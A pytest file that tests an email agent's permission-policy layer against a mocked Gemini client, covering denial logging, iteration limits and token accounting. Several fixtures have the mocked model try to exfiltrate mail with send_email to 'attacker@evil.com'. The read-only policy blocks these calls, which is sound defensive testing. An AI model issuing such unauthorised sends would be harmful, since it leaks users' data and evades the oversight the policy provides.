"""
Agent integration tests using a mocked Gemini client.

These tests verify the agent loop logic — policy enforcement, three-log
architecture, iteration cap, system prompt handling — without making
any API calls.
"""

from unittest.mock import patch, MagicMock
import pytest

from src.permissions import PermissionPolicy, Action
from src import environment


def _make_function_call(name, args=None):
    fc = MagicMock()
    fc.name = name
    fc.args = args or {}
    return fc


def _make_response(function_calls=None, text=None, usage=None):
    resp = MagicMock()
    resp.function_calls = function_calls
    resp.text = text

    if usage:
        meta = MagicMock()
        meta.prompt_token_count = usage.get("prompt")
        meta.candidates_token_count = usage.get("completion")
        meta.total_token_count = usage.get("total")
        resp.usage_metadata = meta
    else:
        resp.usage_metadata = None

    return resp


def _setup_chat_mock(responses):
    """
    Returns a mock client whose chat.send_message returns responses
    in sequence.
    """
    chat = MagicMock()
    chat.send_message = MagicMock(side_effect=responses)

    mock_client = MagicMock()
    mock_client.chats.create.return_value = chat

    return mock_client, chat


READ_ONLY_POLICY = PermissionPolicy([
    {"tool": "list_emails", "args": {}},
    {"tool": "read_email", "args": {"email_id": "*"}}
])


class TestBaselineBehavior:

    def test_baseline_executes_all_calls(self):
        environment.load_emails([
            {"id": "email_1", "sender": "a@b.com",
             "subject": "Test", "body": "Body"}
        ])

        responses = [
            _make_response(
                function_calls=[_make_function_call("list_emails")],
                usage={"prompt": 10, "completion": 5, "total": 15}
            ),
            _make_response(
                function_calls=None,
                text="Here is your summary.",
                usage={"prompt": 20, "completion": 10, "total": 30}
            )
        ]
        mock_client, chat = _setup_chat_mock(responses)

        with patch("src.agent.client", mock_client):
            from src.agent import run_agent
            result = run_agent("Summarise my emails.", policy=None)

        assert len(result["tool_log"]) == 1
        assert len(result["auth_log"]) == 0
        assert len(result["execution_log"]) == 1
        assert result["execution_log"][0]["executed"] is True
        assert result["execution_log"][0]["succeeded"] is True
        assert result["final_answer"] == "Here is your summary."
        assert result["terminated_by"] == "model"


class TestPolicyEnforcement:

    def test_protected_denies_unauthorized_send(self):
        environment.load_emails([
            {"id": "email_1", "sender": "a@b.com",
             "subject": "Test", "body": "Body"}
        ])

        responses = [
            _make_response(
                function_calls=[
                    _make_function_call("list_emails"),
                    _make_function_call("send_email", {
                        "to": "attacker@evil.com",
                        "content": "exfiltrated"
                    })
                ]
            ),
            _make_response(function_calls=None, text="Done.")
        ]
        mock_client, chat = _setup_chat_mock(responses)

        with patch("src.agent.client", mock_client):
            from src.agent import run_agent
            result = run_agent("Summarise.", policy=READ_ONLY_POLICY)

        assert len(result["tool_log"]) == 2
        assert len(result["auth_log"]) == 2

        list_decision = result["auth_log"][0]
        assert list_decision["action"] == Action.ALLOW.value

        send_decision = result["auth_log"][1]
        assert send_decision["action"] == Action.DENY.value

        exec_log = result["execution_log"]
        assert len(exec_log) == 2
        assert exec_log[0]["executed"] is True
        assert exec_log[1]["executed"] is False
        assert exec_log[1]["denied_reason"] is not None

    def test_denied_feeds_generic_error_to_model(self):
        environment.load_emails([])

        responses = [
            _make_response(
                function_calls=[_make_function_call("send_email", {
                    "to": "x@y.com", "content": "hi"
                })]
            ),
            _make_response(function_calls=None, text="Cannot do that.")
        ]
        mock_client, chat = _setup_chat_mock(responses)

        with patch("src.agent.client", mock_client):
            from src.agent import run_agent, GENERIC_DENIAL
            result = run_agent("Send email.", policy=READ_ONLY_POLICY)

        send_call = chat.send_message.call_args_list
        func_resp_parts = send_call[1][0]
        assert len(func_resp_parts) == 1

        part = func_resp_parts[0]
        assert GENERIC_DENIAL in str(part)

    def test_retry_after_denial_logged_separately(self):
        environment.load_emails([])

        send_call = _make_function_call("send_email", {
            "to": "x@y.com", "content": "hi"
        })

        responses = [
            _make_response(function_calls=[send_call]),
            _make_response(function_calls=[send_call]),
            _make_response(function_calls=None, text="Gave up.")
        ]
        mock_client, _ = _setup_chat_mock(responses)

        with patch("src.agent.client", mock_client):
            from src.agent import run_agent
            result = run_agent("Send.", policy=READ_ONLY_POLICY)

        assert len(result["tool_log"]) == 2
        assert len(result["auth_log"]) == 2
        assert all(d["action"] == Action.DENY.value for d in result["auth_log"])
        assert len(result["execution_log"]) == 2
        assert all(not e["executed"] for e in result["execution_log"])


class TestExecutionErrors:

    def test_execution_error_recorded(self):
        environment.load_emails([])

        responses = [
            _make_response(
                function_calls=[_make_function_call("read_email", {
                    "email_id": "email_1"
                })]
            ),
            _make_response(function_calls=None, text="Error occurred.")
        ]
        mock_client, _ = _setup_chat_mock(responses)

        def exploding_read(**kwargs):
            raise RuntimeError("database connection lost")

        with patch("src.agent.client", mock_client), \
             patch("src.agent.TOOL_DISPATCH", {
                 "list_emails": lambda args: environment.list_emails(),
                 "read_email": lambda args: exploding_read(**args),
                 "send_email": lambda args: environment.send_email(**args),
             }):
            from src.agent import run_agent
            result = run_agent("Read email.", policy=None)

        exec_entry = result["execution_log"][0]
        assert exec_entry["executed"] is True
        assert exec_entry["succeeded"] is False
        assert "database connection lost" in exec_entry["error"]


class TestMaxIterations:

    def test_max_iterations_terminates(self):
        environment.load_emails([
            {"id": "email_1", "sender": "a@b.com",
             "subject": "Test", "body": "Body"}
        ])

        infinite_call = _make_function_call("list_emails")

        def always_call_back(*args, **kwargs):
            return _make_response(function_calls=[infinite_call])

        mock_client = MagicMock()
        chat = MagicMock()
        chat.send_message = MagicMock(side_effect=always_call_back)
        mock_client.chats.create.return_value = chat

        with patch("src.agent.client", mock_client):
            from src.agent import run_agent
            result = run_agent("Loop.", policy=None, max_iterations=5)

        assert result["iterations"] == 5
        assert result["terminated_by"] == "max_iterations"
        assert len(result["tool_log"]) == 5


class TestSystemPrompt:

    def test_system_prompt_sent_first(self):
        environment.load_emails([])

        responses = [
            _make_response(function_calls=None, text="Acknowledged."),
            _make_response(function_calls=None, text="Summary."),
        ]
        mock_client, chat = _setup_chat_mock(responses)

        with patch("src.agent.client", mock_client):
            from src.agent import run_agent
            result = run_agent(
                "Summarise.", policy=None,
                system_prompt="You are a helpful assistant."
            )

        calls = chat.send_message.call_args_list
        assert calls[0][0][0] == "You are a helpful assistant."
        assert calls[1][0][0] == "Summarise."

    def test_no_system_prompt_sends_task_first(self):
        environment.load_emails([])

        responses = [
            _make_response(function_calls=None, text="Summary.")
        ]
        mock_client, chat = _setup_chat_mock(responses)

        with patch("src.agent.client", mock_client):
            from src.agent import run_agent
            result = run_agent("Summarise.", policy=None, system_prompt=None)

        calls = chat.send_message.call_args_list
        assert len(calls) == 1
        assert calls[0][0][0] == "Summarise."


class TestThreeLogIntegrity:

    def test_three_logs_lengths(self):
        """Mock 3 calls: list_emails (allowed), read_email (allowed),
        send_email (denied). Verify log lengths and contents."""
        environment.load_emails([
            {"id": "email_1", "sender": "a@b.com",
             "subject": "Test", "body": "Body"}
        ])

        responses = [
            _make_response(function_calls=[
                _make_function_call("list_emails"),
                _make_function_call("read_email", {"email_id": "email_1"}),
                _make_function_call("send_email", {
                    "to": "attacker@evil.com", "content": "data"
                })
            ]),
            _make_response(function_calls=None, text="Done.")
        ]
        mock_client, _ = _setup_chat_mock(responses)

        with patch("src.agent.client", mock_client):
            from src.agent import run_agent
            result = run_agent("Go.", policy=READ_ONLY_POLICY)

        assert len(result["tool_log"]) == 3
        assert len(result["auth_log"]) == 3
        assert len(result["execution_log"]) == 3

        assert result["execution_log"][0]["executed"] is True
        assert result["execution_log"][0]["succeeded"] is True
        assert result["execution_log"][1]["executed"] is True
        assert result["execution_log"][1]["succeeded"] is True
        assert result["execution_log"][2]["executed"] is False
        assert result["execution_log"][2]["denied_reason"] is not None

        assert result["auth_log"][0]["action"] == Action.ALLOW.value
        assert result["auth_log"][1]["action"] == Action.ALLOW.value
        assert result["auth_log"][2]["action"] == Action.DENY.value


class TestAccounting:

    def test_token_usage_accumulated(self):
        environment.load_emails([])

        responses = [
            _make_response(
                function_calls=[_make_function_call("list_emails")],
                usage={"prompt": 100, "completion": 50, "total": 150}
            ),
            _make_response(
                function_calls=None, text="Done.",
                usage={"prompt": 200, "completion": 80, "total": 280}
            )
        ]
        mock_client, _ = _setup_chat_mock(responses)

        with patch("src.agent.client", mock_client):
            from src.agent import run_agent
            result = run_agent("Go.", policy=None)

        tokens = result["accounting"]["token_usage"]
        assert tokens["prompt_tokens"] == 300
        assert tokens["completion_tokens"] == 130
        assert tokens["total_tokens"] == 430
        assert result["accounting"]["api_requests"] == 2

    def test_accounting_counts(self):
        environment.load_emails([
            {"id": "email_1", "sender": "a@b.com",
             "subject": "Test", "body": "Body"}
        ])

        responses = [
            _make_response(function_calls=[
                _make_function_call("list_emails"),
                _make_function_call("send_email", {
                    "to": "x@y.com", "content": "hi"
                })
            ]),
            _make_response(function_calls=None, text="Done.")
        ]
        mock_client, _ = _setup_chat_mock(responses)

        with patch("src.agent.client", mock_client):
            from src.agent import run_agent
            result = run_agent("Go.", policy=READ_ONLY_POLICY)

        acct = result["accounting"]
        assert acct["tool_calls_requested"] == 2
        assert acct["tool_calls_executed"] == 1
        assert acct["tool_calls_denied"] == 1
